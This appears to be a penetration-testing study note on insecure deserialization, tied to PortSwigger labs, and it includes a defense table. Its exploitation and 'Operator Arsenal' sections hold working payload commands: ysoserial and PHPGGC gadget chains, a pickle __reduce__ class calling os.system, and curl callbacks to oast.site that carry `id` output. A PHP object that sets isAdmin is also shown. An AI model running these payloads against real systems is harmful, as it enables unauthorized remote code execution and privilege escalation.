# 🧬 Insecure Deserialization
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** The app deserializes attacker-controllable serialized objects (PHP, Java, Python pickle, .NET, Ruby) without integrity checks.
>
> **FLOW:** SPOT SERIALIZED DATA → TAMPER OBJECT/ATTRS → ABUSE MAGIC METHODS → GADGET CHAIN → RCE
>
> **PRIMARY CHECKS:** base64 blobs starting `O:`/`rO0`/`gASV`/`AAEAAAD` · cookies/params carrying objects
>
> **GOAL:** Privilege escalation via attribute tampering, or full RCE via gadget chains.

---

## 🎯 OBJECTIVE

Deserialization rebuilds a program object from bytes. If those bytes are attacker-controlled, you can change object attributes (e.g. `isAdmin=true`) or — more dangerously — supply an object whose *automatic* lifecycle methods (`__wakeup`, `readObject`, `__reduce__`) execute code. Chaining existing classes ("gadgets") into such a path yields RCE.

---

# 🔎 01 — RECON — spot the format

| Language | Signature |
|---|---|
| **PHP** | `O:4:"User":2:{...}` (often base64/cookie) |
| **Java** | base64 starting `rO0AB...` / magic bytes `AC ED 00 05` |
| **Python pickle** | base64 starting `gASV` / `(dp0` |
| **.NET** | base64 `AAEAAAD/////` (BinaryFormatter) |
| **Ruby** | Marshal `\x04\x08` |

> [!CHECK]
> Decode cookies, hidden fields, and params. If you find a serialized object, that's your target.

---

# 💥 02 — EXPLOITATION

## Attribute tampering (no gadget needed)
> [!WHEN]
> Object fields map to app logic. Edit and re-serialize.
```php
// PHP: flip privilege
O:4:"User":2:{s:8:"username";s:5:"carlos";s:7:"isAdmin";b:1;}
```

## PHP object injection via magic methods
```text
__wakeup() / __destruct() on an available class performs a dangerous action
(file write, eval, command) when your object is deserialized.
```

## Gadget chains → RCE
```bash
# Java — ysoserial generates payloads from library gadgets
java -jar ysoserial.jar CommonsCollections4 'curl https://oast.site/`id`' | base64

# Python pickle — __reduce__ runs on load
python3 -c "import pickle,os,base64;print(base64.b64encode(pickle.dumps(type('x',(object,),{'__reduce__':lambda s:(os.system,('id',))})())).decode())"

# PHP — PHPGGC generates gadget chains for common frameworks
phpggc Laravel/RCE1 system id -b
```

## Signed objects (PHP)
> [!TIP]
> If the blob is HMAC-signed but the secret is leaked/weak (or exposed in phpinfo, source, or a known default), re-sign your tampered object. Check for the secret before assuming it's unexploitable.

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> A tampered object grants elevated state (admin), or a gadget-chain payload triggers an OAST callback / command output confirming RCE. Start with a benign `id`/DNS hit before anything intrusive.

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| Don't deserialize untrusted data | The only real fix |
| Use data-only formats | JSON/XML with a strict schema, no object reconstruction |
| Integrity-protect if unavoidable | HMAC/sign serialized blobs with a strong secret |
| Allowlist classes / harden | e.g. Java `ObjectInputFilter`; disable dangerous resolvers |

---

# ⚡ 05 — QUICK REFERENCE

| Lang | Signature | Tool |
|---|---|---|
| PHP | `O:` | PHPGGC |
| Java | `rO0AB` | ysoserial |
| Python | `gASV`/pickle | manual `__reduce__` |
| .NET | `AAEAAAD` | ysoserial.net |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **Two tiers: tamper attributes (easy, privilege), or chain gadgets (hard, RCE).** First decode every cookie/param and recognize the format from its signature. Try the cheap win — flip `isAdmin`/role and re-serialize. For RCE, let **ysoserial / PHPGGC** build a chain from libraries the app loads. Magic methods (`__wakeup`, `readObject`, `__reduce__`) are what make deserialization dangerous.

---

# 🧰 OPERATOR ARSENAL

### Generate payloads
```bash
# Java
java -jar ysoserial.jar CommonsCollections4 'curl oast.site/`id`' | base64 -w0
java -jar ysoserial.jar URLDNS http://oast.site        # safe detection gadget
# PHP
phpggc Laravel/RCE1 system id -b                       # base64
phpggc Symfony/RCE4 exec 'id' -b
# .NET
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "ping oast.site"
```
### Python pickle RCE
```python
import pickle,os,base64
class E:
    def __reduce__(self): return (os.system,("curl oast.site/`id`",))
print(base64.b64encode(pickle.dumps(E())).decode())
```
### PHP attribute tamper
```php
O:4:"User":2:{s:8:"username";s:6:"carlos";s:7:"isAdmin";b:1;}
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Decoded cookies/params; identified format by signature
> - [ ] Cheap win: tamper attributes (isAdmin/role) + re-serialize
> - [ ] Detection gadget first (URLDNS / DNS) before RCE chain
> - [ ] Built gadget chain (ysoserial / phpggc) matching loaded libs
> - [ ] If signed → checked for leaked/weak/default secret to re-sign

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
